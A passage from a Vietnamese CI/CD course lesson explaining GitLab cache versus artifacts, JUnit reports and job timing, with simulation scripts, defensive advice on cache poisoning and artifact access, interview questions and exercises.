<div class="callout warn"><p>Theo mặc định, nhánh được bảo vệ (protected) và nhánh thường <strong>không dùng chung cache</strong>: GitLab thêm đuôi <code>-protected</code> hoặc <code>-non_protected</code> vào khoá. Khoá trong <code>fallback_keys</code> cũng bị thêm đuôi như vậy. Nên nếu <code>main</code> được bảo vệ còn nhánh tính năng thì không, dòng <code>npm-$CI_DEFAULT_BRANCH</code> ở trên <strong>không</strong> lấy được cache do <code>main</code> tạo; nó chỉ trúng cache cùng loại bảo vệ. Khoá <code>npm-chung</code> ở cách 1 cũng vậy.</p></div>
<table>
<thead><tr><th><code>cache:policy</code></th><th>Đầu job</th><th>Cuối job</th><th>Dùng khi</th></tr></thead>
<tbody>
<tr><td><code>pull-push</code> (mặc định)</td><td>Tải</td><td>Ghi lại</td><td>Một job "chủ" làm đầy cache</td></tr>
<tr><td><code>pull</code></td><td>Tải</td><td>Không ghi</td><td>Các job chỉ dùng; đỡ giờ nén và tải lên</td></tr>
<tr><td><code>push</code></td><td>Không tải</td><td>Ghi</td><td>Job chuyên dựng lại cache từ đầu</td></tr>
</tbody>
</table>
<p>Một job khai được tối đa bốn cache, ví dụ một cho npm và một cho thư viện Maven.</p>

<h3>Hai runner: cache "mất tích" mà không ai xoá</h3>
<p>Với executor docker (runner chạy mỗi job trong một container), cache mặc định nằm trong một volume Docker (vùng đĩa do Docker quản) trên chính máy đó. Có hai runner không dùng distributed cache nghĩa là có hai tủ đồ riêng. Lưu <code>02-kho.mjs</code> cạnh tệp CI:</p>
<pre><code class="language-javascript">// MÔ PHỎNG hai runner: cache nằm trên từng runner, artifact nằm trên máy chủ GitLab.
// Tệp được chép THẬT giữa các thư mục tạm. Chạy: node 02-kho.mjs
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/caching và /ci/yaml');
const ci = yaml.load(fs.readFileSync(new URL('./labflow.gitlab-ci.yml', import.meta.url), 'utf8'));
const goc = fs.mkdtempSync(path.join(os.tmpdir(), 'jgc72-'));
const kho = (...p) =&gt; path.join(goc, ...p);
const KHOA = 'npm-&lt;băm lockfile&gt;';

function chayJob(ten, runner, pipeline, ngay = 0) {
  const job = ci[ten];
  const cache = job.cache ?? ci.default.cache;
  const lam = kho('job'); // mỗi job một container mới
  fs.rmSync(lam, { recursive: true, force: true });
  fs.mkdirSync(lam, { recursive: true });
  const dong = [&#96;&#36;{ten} (pipeline &#36;{pipeline}, &#36;{runner})&#96;];
  const coCache = !Array.isArray(cache);

  // 1) khôi phục cache — trước artifact
  const noiCache = kho(runner, 'cache');
  if (coCache) {
    const trung = fs.existsSync(noiCache);
    if (trung) fs.cpSync(noiCache, path.join(lam, '.npm'), { recursive: true });
    dong.push(&#96;  cache    &#36;{KHOA}: &#36;{trung ? 'TRÚNG' : 'TRƯỢT, tải lại từ registry'}&#96;);
  } else dong.push('  cache    tắt (cache: [])');

  // 2) tải artifact từ máy chủ
  const can = job.dependencies ?? ci.stages.slice(0, ci.stages.indexOf(job.stage))
    .flatMap((s) =&gt; Object.keys(ci).filter((k) =&gt; ci[k].stage === s));
  for (const nguon of can) {
    const a = kho('gitlab', &#96;&#36;{pipeline}-&#36;{nguon}&#96;);
    const han = ci[nguon].artifacts.expire_in;
    const soNgay = han === '1 week' ? 7 : 1;
    if (ngay &gt; soNgay) {
      dong.push(&#96;  artifact của &#36;{nguon}: đã hết hạn (&#36;{han}) -&gt; JOB HỎNG&#96;);
      console.log(dong.join('&#92;n'));
      return;
    }
    fs.cpSync(a, lam, { recursive: true });
    dong.push(&#96;  artifact của &#36;{nguon}: tải được (&#36;{ci[nguon].artifacts.paths.join(', ')})&#96;);
  }

  // 3) script (rút gọn)
  const ghi = (tep) =&gt; {
    fs.mkdirSync(path.dirname(path.join(lam, tep)), { recursive: true });
    fs.writeFileSync(path.join(lam, tep), 'x');
  };
  if (ten !== 'smoke') ghi('.npm/goi.tgz');
  if (ten === 'test') ghi('bao-cao/junit.xml');
  if (ten === 'build') ghi('dist/src/server.mjs');
  if (ten === 'smoke') dong.push(&#96;  dist/src/server.mjs có mặt: &#36;{fs.existsSync(path.join(lam, 'dist/src/server.mjs'))}&#96;);

  // 4) lưu cache (nếu policy cho đẩy) và tải artifact lên
  if (coCache &amp;&amp; cache.policy !== 'pull') {
    fs.cpSync(path.join(lam, '.npm'), noiCache, { recursive: true });
    dong.push(&#96;  policy &#36;{cache.policy}: ghi cache vào đĩa của &#36;{runner}&#96;);
  } else if (coCache) dong.push('  policy pull: chỉ đọc, không ghi');
  for (const p of job.artifacts?.paths ?? [])
    fs.cpSync(path.join(lam, p), kho('gitlab', &#96;&#36;{pipeline}-&#36;{ten}&#96;, p), { recursive: true });
  console.log(dong.join('&#92;n'));
}

try {
  chayJob('test', 'runner-A', 101);
  chayJob('build', 'runner-B', 101);
  chayJob('smoke', 'runner-A', 101);
  console.log('&#92;n--- pipeline sau, lockfile không đổi ---');
  chayJob('test', 'runner-A', 102);
  console.log('&#92;n--- 3 ngày sau, bấm chạy lại smoke của pipeline 101 (không còn là pipeline mới nhất) ---');
  chayJob('smoke', 'runner-B', 101, 3);
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<p>Chạy <code>node 02-kho.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/caching và /ci/yaml
test (pipeline 101, runner-A)
  cache    npm-&lt;băm lockfile&gt;: TRƯỢT, tải lại từ registry
  policy pull-push: ghi cache vào đĩa của runner-A
build (pipeline 101, runner-B)
  cache    npm-&lt;băm lockfile&gt;: TRƯỢT, tải lại từ registry
  artifact của test: tải được (bao-cao/)
  policy pull: chỉ đọc, không ghi
smoke (pipeline 101, runner-A)
  cache    tắt (cache: [])
  artifact của build: tải được (dist/)
  dist/src/server.mjs có mặt: true

--- pipeline sau, lockfile không đổi ---
test (pipeline 102, runner-A)
  cache    npm-&lt;băm lockfile&gt;: TRÚNG
  policy pull-push: ghi cache vào đĩa của runner-A

--- 3 ngày sau, bấm chạy lại smoke của pipeline 101 (không còn là pipeline mới nhất) ---
smoke (pipeline 101, runner-B)
  cache    tắt (cache: [])
  artifact của build: đã hết hạn (1 day) -&gt; JOB HỎNG</div>
<p>Mô phỏng giữ: cache theo từng runner, thứ tự cache rồi artifact, <code>policy</code>, <code>dependencies</code>, artifact hết hạn thì job hỏng. Nó <strong>bỏ qua</strong>: container thật, nén, distributed cache, đuôi khoá theo nhánh bảo vệ.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">A</span><div class="lz-nbody"><div class="lz-ntitle">runner-A: tủ cache của A</div><div class="lz-nsub">test ghi vào. Job sau rơi đúng vào A mới trúng.</div></div></div>
<div class="lz-node"><span class="lz-badge">B</span><div class="lz-nbody"><div class="lz-ntitle">runner-B: tủ cache của B</div><div class="lz-nsub">build rơi vào đây nên trượt. Job vẫn đúng, chỉ chậm.</div></div></div>
<div class="lz-node"><span class="lz-badge">G</span><div class="lz-nbody"><div class="lz-ntitle">Máy chủ GitLab: artifact</div><div class="lz-nsub">Runner nào cũng tải được, cho tới khi hết hạn.</div></div></div>
</div>
<p>Còn một chi tiết trong output: <code>build</code> tải cả artifact của <code>test</code> dù chẳng cần báo cáo. Đó là mặc định "tải hết của các chặng trước". Bài thực hành sẽ sửa.</p>
<p>Khi nghi cache bị hỏng, vào <strong>Build → Pipelines</strong>, mở <strong>More actions</strong>, chọn <strong>Clear runner caches</strong> (cần vai trò Developer trở lên). Nó chuyển sang tên cache mới; tệp cũ không bị xoá khỏi đĩa runner, nên đĩa vẫn phải dọn riêng.</p>

<h3>Artifact: chuyển giữa job, và có hạn</h3>
<p><strong>Job sau nhận artifact của ai?</strong> Mặc định là của mọi job ở các chặng trước. Job có <code>needs</code> chỉ tải artifact của các job kể trong <code>needs</code>, không tải của mọi chặng trước; <code>needs: []</code> thì không tải gì. Ví dụ pipeline có <code>test</code> (chặng 1), <code>build</code> (chặng 2) và một job <code>smoke</code> ở chặng 3:</p>
<table>
<thead><tr><th>Job <code>smoke</code> viết</th><th>Tải artifact của</th></tr></thead>
<tbody>
<tr><td>Không có <code>needs</code>, không có <code>dependencies</code></td><td><code>test</code> và <code>build</code></td></tr>
<tr><td><code>needs: [build]</code></td><td>Chỉ <code>build</code></td></tr>
<tr><td><code>needs: []</code></td><td>Không của job nào; thư mục <code>dist/</code> sẽ không có</td></tr>
</tbody>
</table>
<table>
<thead><tr><th>Khoá</th><th>Nghĩa</th></tr></thead>
<tbody>
<tr><td><code>artifacts:paths</code></td><td>Tệp cần lưu, tính từ thư mục dự án.</td></tr>
<tr><td><code>artifacts:exclude</code></td><td>Bỏ bớt tệp khớp mẫu. Không tự quét xuống thư mục con, phải viết mẫu như <code>dist/**/*.map</code>.</td></tr>
<tr><td><code>artifacts:when</code></td><td><code>on_success</code> (mặc định), <code>on_failure</code>, <code>always</code>.</td></tr>
<tr><td><code>artifacts:expire_in</code></td><td>Hạn giữ: <code>42</code> (giây), <code>2h20min</code>, <code>1 week</code>, <code>never</code>. Không ghi thì theo cài đặt của máy chủ GitLab.</td></tr>
<tr><td><code>dependencies</code></td><td>Chỉ tải artifact của các job kể tên (ở chặng trước). <code>[]</code> là không tải gì.</td></tr>
<tr><td><code>needs:artifacts</code></td><td>Với job dùng <code>needs</code>: <code>true</code> (mặc định) hoặc <code>false</code>.</td></tr>
</tbody>
</table>
<p>Tài liệu dặn không nên dùng <code>dependencies</code> và <code>needs</code> trong cùng một job. Đã dùng <code>needs</code> thì điều khiển bằng <code>needs:artifacts</code>.</p>
<p><strong>Hạn giữ có hai ngoại lệ.</strong> Mặc định GitLab vẫn giữ artifact của pipeline mới hoàn thành nhất và pipeline thành công mới nhất trên mỗi nhánh/tag, kể cả khi đã quá <code>expire_in</code>; cài đặt này tắt được. Ngoài ra trang job có nút <strong>Keep</strong> để giữ hẳn. Về dung lượng: kích thước artifact tối đa của <strong>mỗi job</strong> trên GitLab.com là 1 GB (đã nén). Đây không phải tổng của cả project.</p>
<p><strong>Nếu… thì sao</strong> thứ Hai bạn bấm chạy lại job deploy của một pipeline cũ để quay lui, mà artifact đã hết hạn? Theo tài liệu, job phụ thuộc vào artifact đã hết hạn hoặc bị xoá sẽ <strong>hỏng</strong>. Vì vậy bản để quay lui nên là thứ sống lâu hơn artifact, chẳng hạn ảnh Docker trong registry (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-8-1-registry">bài 8.1</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — để kết quả build vào cache "cho tiện".</strong> Trên một runner duy nhất nó chạy đúng nhiều tuần liền. Tới khi thêm runner thứ hai, hoặc ai bấm xoá cache, job deploy nhận thư mục rỗng, hoặc tệ hơn: nhận bản build CŨ còn nằm trong tủ. Tránh: thứ job sau <em>bắt buộc</em> phải có thì dùng <code>artifacts</code>.</p></div>

<h3>Báo cáo test: artifacts:reports:junit</h3>
<p>Không có báo cáo, muốn biết test nào hỏng bạn phải cuộn log. <code>artifacts:reports:junit</code> đưa tệp XML cho GitLab đọc: kết quả hiện ở tab <strong>Tests</strong> của pipeline và ở khung tóm tắt test trong merge request (yêu cầu gộp nhánh). Node có sẵn trình xuất JUnit, không cần cài gì.</p>
<p>Điểm hay hiểu sai nhất: <strong>báo cáo không quyết định job xanh hay đỏ</strong>. Chỉ mã thoát của script quyết định. Lưu <code>04-junit.mjs</code> và chạy <code>node 04-junit.mjs ../labflow</code>:</p>
<pre><code class="language-javascript">// CHẠY THẬT node --test với reporter junit, trên bản sao tạm của LabFlow. Chạy: node 04-junit.mjs
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const nguon = path.resolve(process.argv[2] ?? '../jgc-0-1-lab/labflow');
const goc = fs.mkdtempSync(path.join(process.cwd(), 'tam-junit-'));
fs.cpSync(nguon, goc, { recursive: true });
const LENH = 'node --test --test-reporter=spec --test-reporter-destination=stdout'
  + ' --test-reporter=junit --test-reporter-destination=bao-cao/junit.xml';

function chay(tieuDe, duoi = '') {
  fs.rmSync(path.join(goc, 'bao-cao'), { recursive: true, force: true });
  fs.mkdirSync(path.join(goc, 'bao-cao'));
  const r = spawnSync('bash', ['-eo', 'pipefail', '-c', LENH + duoi], { cwd: goc, encoding: 'utf8', timeout: 15000 });
  const xml = fs.readFileSync(path.join(goc, 'bao-cao/junit.xml'), 'utf8');
  const dem = (re) =&gt; (xml.match(re) ?? []).length;
  console.log(&#96;&#36;{tieuDe}&#92;n  mã thoát: &#36;{r.status} | trong junit.xml: &#36;{dem(/&lt;testcase /g)} testcase, &#36;{dem(/&lt;failure /g)} failure&#96;);
  return xml;
}

try {
  chay('A. mọi test đúng');
  fs.writeFileSync(path.join(goc, 'test/gio-sai.test.mjs'), &#96;import { test } from 'node:test';
import assert from 'node:assert/strict';
import { trungLich } from '../src/dat-phong.mjs';
test('khac phong thi khong trung (co tinh viet sai)', () =&gt; {
  assert.equal(trungLich({ phong: 'A1', tu: 7, den: 9 }, { phong: 'B2', tu: 7, den: 9 }), true);
});
&#96;);
  const xml = chay('B. thêm một test sai');
  chay('C. test sai + đuôi "|| true"', ' || true');
  console.log('&#92;nBa dòng đầu của testcase hỏng trong junit.xml (lượt B):');
  const dong = xml.split('&#92;n');
  const i = dong.findIndex((d) =&gt; d.includes('co tinh viet sai'));
  console.log(dong.slice(i, i + 3).map((d) =&gt; d.trim().replace(/ (time|file)="[^"]*"/g, '').slice(0, 110)).join('&#92;n'));
} finally {
  fs.rmSync(goc, { recursive: true, force: true });
}</code></pre>
<div class="out">A. mọi test đúng
  mã thoát: 0 | trong junit.xml: 2 testcase, 0 failure
B. thêm một test sai
  mã thoát: 1 | trong junit.xml: 3 testcase, 1 failure
C. test sai + đuôi "|| true"
  mã thoát: 0 | trong junit.xml: 3 testcase, 1 failure

Ba dòng đầu của testcase hỏng trong junit.xml (lượt B):
&lt;testcase name="khac phong thi khong trung (co tinh viet sai)" classname="test" failure="Expected values to be
&lt;failure type="testCodeFailure" message="Expected values to be strictly equal:&amp;#10;&amp;#10;false !== true"&gt;
[Error [ERR_TEST_FAILURE]: Expected values to be strictly equal:</div>
<p>Lượt C là tai hoạ: báo cáo ghi rõ một test hỏng, mà mã thoát là 0, nên GitLab sẽ cho job xanh và job deploy phía sau vẫn chạy. Khác với Jenkins: ở đó bước <code>junit</code> có thể tự hạ build xuống UNSTABLE (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-5-post">bài 2.5</a>).</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — thêm <code>|| true</code> để "vẫn lấy được báo cáo khi test đỏ".</strong> Không cần. Tài liệu nói artifact khai trong <code>reports</code> được tải lên dù job thành công hay thất bại. Còn muốn mở được tệp XML hoặc thư mục báo cáo trong artifact thì thêm <code>paths</code> và <code>when: always</code>, như tệp CI của bài.</p></div>
<p>Hai giới hạn nên biết: mỗi tệp báo cáo dưới 30 MB và tổng mỗi job dưới 100 MB; test trùng tên thì chỉ cái đầu được dùng. Tách hai job chạy cùng bộ test trên hai phiên bản Node thì nhớ đặt tên test hoặc đọc kết quả cho đúng. Đọc thêm cách làm báo cáo ở <a href="/courses/testing/learn?lessonSlug=tst-9-2-bao-cao">Testing 9.2</a>.</p>
<p>Còn các loại <code>reports</code> khác: <code>coverage_report</code> (đánh dấu dòng chưa được test ngay trong phần so sánh của merge request) và <code>dotenv</code> (chuyển biến sang job sau).</p>

<h3>Đo thời gian từng job</h3>
<p>Chữa build chậm mà không đo giống uống thuốc không khám. Ba nơi xem:</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">Cả dự án</span><span class="lz-v">CI/CD analytics: xu hướng thời gian và tỉ lệ thành công của pipeline.</span></div>
<div class="lz-layer"><span class="lz-k">Một pipeline</span><span class="lz-v">API job: <code>duration</code> (thời gian chạy) và <code>queued_duration</code> (thời gian xếp hàng) của từng job.</span></div>
<div class="lz-layer"><span class="lz-k">Một job</span><span class="lz-v">Log có dấu thời gian từng dòng (cần GitLab Runner 18.7 trở lên; bật/tắt bằng biến <code>FF_TIMESTAMPS</code>).</span></div>
</div>
<p>Công cụ nhỏ sau gọi API, xếp job theo thời gian chạy. Lưu <code>do-job.mjs</code>:</p>
<pre><code class="language-javascript">// Xếp hạng job của một pipeline theo thời gian, đọc từ API GitLab.
// Dùng: GITLAB_TOKEN=... node do-job.mjs &lt;project-id&gt; &lt;pipeline-id&gt; [địa-chỉ-GitLab]
const [project, pipeline, base = 'https://gitlab.com'] = process.argv.slice(2);
const token = process.env.GITLAB_TOKEN;
if (!project || !pipeline || !token) {
  console.error('thiếu: project-id, pipeline-id hoặc biến GITLAB_TOKEN');
  process.exit(2);
}
const url = &#96;&#36;{base}/api/v4/projects/&#36;{project}/pipelines/&#36;{pipeline}/jobs?per_page=100&#96;;
const res = await fetch(url, { headers: { 'PRIVATE-TOKEN': token }, signal: AbortSignal.timeout(10000) });
if (!res.ok) {
  console.error(&#96;API trả &#36;{res.status}&#96;);
  process.exit(1);
}
const jobs = await res.json();
const s = (x) =&gt; (x ?? 0).toFixed(0).padStart(5);
console.log('job        chặng      chờ(s) chạy(s)  trạng thái');
for (const j of jobs.sort((a, b) =&gt; (b.duration ?? 0) - (a.duration ?? 0)))
  console.log(&#96;&#36;{j.name.padEnd(10)} &#36;{j.stage.padEnd(10)} &#36;{s(j.queued_duration)}  &#36;{s(j.duration)}   &#36;{j.status}&#96;);
const tong = (k) =&gt; jobs.reduce((t, j) =&gt; t + (j[k] ?? 0), 0).toFixed(0);
console.log(&#96;cộng lại: chờ &#36;{tong('queued_duration')} s, chạy &#36;{tong('duration')} s (job song song nên đây KHÔNG phải thời gian pipeline)&#96;);</code></pre>
<p>Máy soạn không có GitLab, nên <code>05-do-job.mjs</code> dựng một máy chủ giả trên <code>127.0.0.1:20401</code> trả về bốn job với số tự đặt, rồi gọi đúng tệp trên:</p>
<div class="out">SỐ LIỆU GIẢ ĐỊNH, máy chủ giả trên 127.0.0.1 — không phải pipeline thật
job        chặng      chờ(s) chạy(s)  trạng thái
test       test           4     95   success
build      build        118     41   success
lint       test          96     38   success
smoke      smoke          3     12   success
cộng lại: chờ 221 s, chạy 186 s (job song song nên đây KHÔNG phải thời gian pipeline)</div>
<p>Đọc: <code>test</code> chạy lâu nhất, đó là chỗ cache và chia test có thể giúp. Nhưng <code>build</code> <em>chờ</em> 118 giây mà chỉ chạy 41 giây: thêm cache cho <code>build</code> không chữa được, cần thêm chỗ chạy.</p>
<p>Với pipeline thật của bạn: tạo personal access token (mã truy cập cá nhân) chỉ có quyền <code>read_api</code>, hạn ngắn. Lấy project ID ở trang chính của project, pipeline ID ở trang pipeline.</p>
<pre><code class="language-bash">read -rs GITLAB_TOKEN &amp;&amp; export GITLAB_TOKEN   <span class="tok-comment"># dán token, không hiện lên màn hình, không vào lịch sử lệnh</span>
node do-job.mjs PROJECT_ID PIPELINE_ID
unset GITLAB_TOKEN</code></pre>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab) — trên máy bạn, cần thấy:</strong> mỗi job của pipeline một dòng, có số giây chờ và chạy. Lỗi 401 là token sai; 404 thường là sai ID hoặc token không thấy project đó. <strong>Đạt khi:</strong> số giây chạy của một job gần khớp với số trên trang job.</p></div>

<h3>Góc kẻ xấu: cache và artifact cũng là cửa vào</h3>
<p>Cache là thứ job này ghi, job khác tin và dùng. Kẻ nào chạy được mã trong một job có quyền ghi cache có thể đặt tệp độc vào đó, rồi chờ job quan trọng lấy ra. Cách này gọi là <strong>cache poisoning</strong> (đầu độc bộ đệm).</p>
<p>Vụ thật: gói Python Ultralytics trên PyPI, tháng 12/2024. Theo bài phân tích của PyPI, kẻ tấn công chiếm workflow GitHub Actions của dự án, và điều tra sau đó cho thấy cuộc tấn công nhắm vào cache của GitHub Actions dùng lúc build. Các bản 8.3.41, 8.3.42, 8.3.45, 8.3.46 bị ảnh hưởng và đã gỡ. Một khuyến nghị của bài: tránh dùng cache chung khi build và phát hành. Đây là GitHub Actions, nhưng bài học áp thẳng cho GitLab.</p>
<p>Artifact có rủi ro khác: <code>artifacts:access</code> mặc định là <code>all</code>, nghĩa là với pipeline công khai thì <em>ai cũng tải được</em>. Một tệp <code>.env</code> lọt vào <code>dist/</code> là lộ bí mật. Job phát hành nên viết thận trọng:</p>
<pre><code class="language-yaml">dong-goi-phat-hanh:
  script:
    - mkdir -p dist/ci
    - cp -r src package.json package-lock.json dist/
    - cp ci/smoke.sh dist/ci/
  cache: []
  artifacts:
    paths: [dist/]
    exclude: ["dist/**/*.map"]
    access: developer
    expire_in: 1 day</code></pre>
<ul>
<li><code>script</code> đóng gói <code>dist/</code> giống job <code>build</code>, nên artifact có đúng các tệp cần phát hành.</li>
<li><code>cache: []</code>: job phát hành không tin tủ đồ chung. Nếu nó chạy <code>npm ci</code> (ví dụ nhận từ <code>default.before_script</code>), gói được tải sạch từ registry. Chậm hơn, đáng.</li>
<li><code>access: developer</code>: chỉ người từ vai trò Developer trở lên tải được. Giá trị khác: <code>maintainer</code>, <code>none</code>. Khoá này chỉ chặn đường giao diện và API; tài liệu cảnh báo job CI dùng job token vẫn có thể lấy artifact.</li>
<li>Giữ nguyên mặc định tách cache giữa nhánh bảo vệ và nhánh thường. Đừng tắt chỉ để tăng tỉ lệ trúng.</li>
<li><code>exclude</code> để gọn gói, không phải để giấu bí mật. Bí mật đừng nằm trong thư mục đóng gói ngay từ đầu. Biến bí mật học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-4-bien">bài 7.4</a>.</li>
</ul>

<h3>Đối chiếu ba nền</h3>
<table>
<thead><tr><th>Việc</th><th>GitHub Actions</th><th>Jenkins</th><th>GitLab CI</th></tr></thead>
<tbody>
<tr><td>Tăng tốc cài thư viện</td><td><code>actions/cache</code> hoặc cache của <code>setup-node</code></td><td>Giữ thư mục cache trên agent, mount vào container (<a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>)</td><td><code>cache</code></td></tr>
<tr><td>Chuyển tệp giữa bước ở máy khác</td><td><code>upload-artifact</code> + <code>download-artifact</code></td><td><code>stash</code> + <code>unstash</code></td><td><code>artifacts</code> (tự tải)</td></tr>
<tr><td>Giữ sản phẩm để người tải</td><td><code>upload-artifact</code></td><td><code>archiveArtifacts</code></td><td><code>artifacts</code> + <code>expire_in</code></td></tr>
<tr><td>Báo cáo test</td><td>Thường qua action hoặc annotation</td><td><code>junit</code></td><td><code>artifacts:reports:junit</code></td></tr>
</tbody>
</table>
<p>Cách khoá cache trong các action <code>setup-*</code> đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-4-4-setup">GitHub Actions 4.4</a>.</p>

<h3>Chạy thử từng bước 2: đưa lên GitLab thật</h3>
<p>LabFlow chưa có thư viện nào, nên cache sẽ không có gì để lưu. Trên một nhánh thử, thêm một gói rất nhỏ để có lockfile. Đứng trong <code>jgc-lab/labflow</code>:</p>
<pre><code class="language-bash">git switch -c thu-7-2
npm install ms@2.1.3                     <span class="tok-comment"># tạo package-lock.json</span>
printf '.npm/&#92;nbao-cao/&#92;ndist/&#92;n' &gt;&gt; .gitignore
cp ../b72/labflow.gitlab-ci.yml .gitlab-ci.yml
git add .gitlab-ci.yml .gitignore package.json package-lock.json
git commit -m "ci: thu cache va artifacts"
git push -u origin thu-7-2</code></pre>
<p>Chạy xong pipeline đầu, bấm <strong>Run pipeline</strong> lần nữa trên cùng nhánh.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có GitLab Runner) — trên máy bạn, cần thấy:</strong> lần đầu, log job <code>test</code> báo chưa có cache và cuối job tạo cache; lần hai, đầu job khôi phục được cache, <code>npm ci</code> vẫn chạy. Pipeline có tab Tests với 2 test; job <code>build</code> có nút tải artifact; job <code>smoke</code> in <code>SMOKE OK</code>. <strong>Đạt khi:</strong> đủ bốn điều đó. Nhánh thử xong thì <code>git switch -</code>, không gộp gói <code>ms</code> vào <code>main</code>.</p></div>

<h3>cuongthai.com: khi nào cần, khi nào chưa</h3>
<div class="note-ct"><p>cuongthai.com build ảnh Docker ở máy nhà, VPS chỉ kéo về và tráo container. Một lý do từng xảy ra: cache build phình 7,6 GB trên chính đĩa chứa PostgreSQL. Ở đây "artifact" thật là ảnh Docker trong registry, còn "cache" là các lớp build trên máy nhà. GitHub Actions của dự án chỉ chạy lint và typecheck, nên chưa cần chuyển tệp giữa job.</p></div>
<p>Cơ chế của bài đáng dùng khi pipeline có từ hai job trở lên cần chung kết quả, hoặc nhiều người chờ pipeline trong ngày. Và nhớ bài học đĩa đầy: cache nào cũng chiếm đĩa của <em>ai đó</em>. Runner tự host thì "ai đó" là bạn. Chia sẻ cache lúc build ảnh học ở <a href="/courses/docker/learn?lessonSlug=dk-5-4-cache-ci">Docker 5.4</a>.</p>

<h3>Ở công ty làm thế nào</h3>
<ul>
<li>Khoá cache theo lockfile; một job làm đầy cache, các job còn lại <code>pull</code>.</li>
<li>Nhiều runner thì đội hạ tầng bật distributed cache (kho kiểu S3). Intern thường không cấu hình, nhưng cần biết hỏi "runner mình có distributed cache không?".</li>
<li>Artifact luôn có <code>expire_in</code>, vì đĩa của GitLab tự host không vô hạn.</li>
<li>Merge request bắt buộc có báo cáo test để người review thấy test nào mới hỏng.</li>
<li>Job phát hành production không dùng cache chung, và artifact không để công khai.</li>
<li>Việc hay giao cho intern: "thêm cache cho job test và đo trước/sau", "hiện kết quả test lên merge request", "artifact đang chiếm đĩa, đặt hạn".</li>
</ul>

<h3>Phỏng vấn viên sẽ hỏi</h3>
<p><strong>1 (intern). "cache khác artifacts thế nào?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> cache để tăng tốc, không bảo đảm còn, thường là thư viện tải về. artifacts là kết quả của job, lưu trên GitLab, job sau tải được, có hạn.</li>
<li><em>Đào sâu:</em> "Vì sao không để <code>dist/</code> vào cache?" Vì cache có thể trượt hoặc trả bản cũ, mà deploy cần đúng bản vừa build.</li>
<li><em>Lỗi hay gặp:</em> nói "cache dùng trong một pipeline, artifacts giữa các pipeline". Ngược với cách dùng thường gặp.</li>
</ul>
<p><strong>2 (intern/fresher). "Đã có cache sao <code>npm ci</code> vẫn chạy lâu?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> cache <code>.npm</code> chỉ bỏ phần tải; <code>npm ci</code> vẫn xoá <code>node_modules</code> và cài lại. Có thể cache còn trượt: khoá đổi, runner khác, hoặc nhánh thường không thấy cache của nhánh bảo vệ.</li>
<li><em>Đào sâu:</em> "Kiểm thế nào?" Đọc log đoạn khôi phục cache, xem tên khoá và runner.</li>
<li><em>Lỗi hay gặp:</em> đổi sang <code>npm install</code> cho nhanh mà quên là nó có thể sửa lockfile.</li>
</ul>
<p><strong>3 (1–2 năm). "Test đỏ trong báo cáo mà job vẫn xanh, vì sao?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> báo cáo JUnit không đổi trạng thái job; mã thoát của lệnh test đã bị nuốt (<code>|| true</code>, hoặc script bọc ngoài trả 0).</li>
<li><em>Đào sâu:</em> "<code>allow_failure</code> khác gì?" Job vẫn được đánh dấu hỏng, có cảnh báo, nhưng không chặn pipeline.</li>
<li><em>Lỗi hay gặp:</em> đi sửa tệp XML thay vì sửa mã thoát.</li>
</ul>
<p><strong>4 (3+ năm). "Pipeline chậm. Bạn làm gì đầu tiên, và cache có rủi ro gì?"</strong></p>
<ul>
<li><em>Trả lời mẫu:</em> đo <code>queued_duration</code> và <code>duration</code> từng job, tìm chuỗi dài nhất, rồi mới chọn cache, DAG, chia test hay thêm runner. Cache có rủi ro bị đầu độc và dùng đồ cũ.</li>
<li><em>Đào sâu:</em> "Job phát hành xử lý cache ra sao?" Không dùng cache chung; ghim phiên bản bằng lockfile.</li>
<li><em>Lỗi hay gặp:</em> đề xuất cache tất cả mà không đo thời gian nén và tải lên.</li>
</ul>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok"><ol>
<li>Chạy <code>node 01-khoa.mjs</code>. Thêm một commit <code>c6</code> vào mảng <code>cacCommit</code> chỉ thêm tệp <code>README.md</code> so với <code>v1</code>. Đoán TRÚNG hay TRƯỢT trước khi chạy lại.</li>
<li>Trong <code>labflow.gitlab-ci.yml</code>, thêm <code>dependencies: []</code> cho job <code>build</code> rồi chạy <code>node 02-kho.mjs</code>.</li>
<li>Đổi <code>expire_in</code> của <code>build</code> thành <code>1 week</code>, chạy lại <code>node 02-kho.mjs</code> và đọc khối "3 ngày sau".</li>
<li>Chạy <code>node 04-junit.mjs ../labflow</code> và chỉ ra lượt nào GitLab sẽ cho xanh dù có test hỏng.</li>
<li>Làm "Chạy thử từng bước 2", rồi dùng <code>do-job.mjs</code> so job <code>test</code> của hai lần chạy.</li>
</ol><p><strong>Đạt khi:</strong> bước 1 dòng <code>c6</code> in TRÚNG; bước 2 job <code>build</code> không còn dòng "artifact của test"; bước 3 <code>smoke</code> chạy lại in "artifact của build: tải được"; bước 4 bạn chỉ đúng lượt C; bước 5 bạn ghi được bảng thời gian trước/sau, kể cả khi cache không làm nhanh hơn vì dự án quá nhỏ.</p></div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Cache (bộ đệm)</span><span class="v">Tệp giữ lại để lần sau đỡ phải tải; mất thì chỉ chậm.</span></div>
<div class="kv"><span class="k">Artifact (tệp kết quả được lưu)</span><span class="v">Tệp job tạo ra, GitLab giữ, job sau hoặc người tải về được.</span></div>
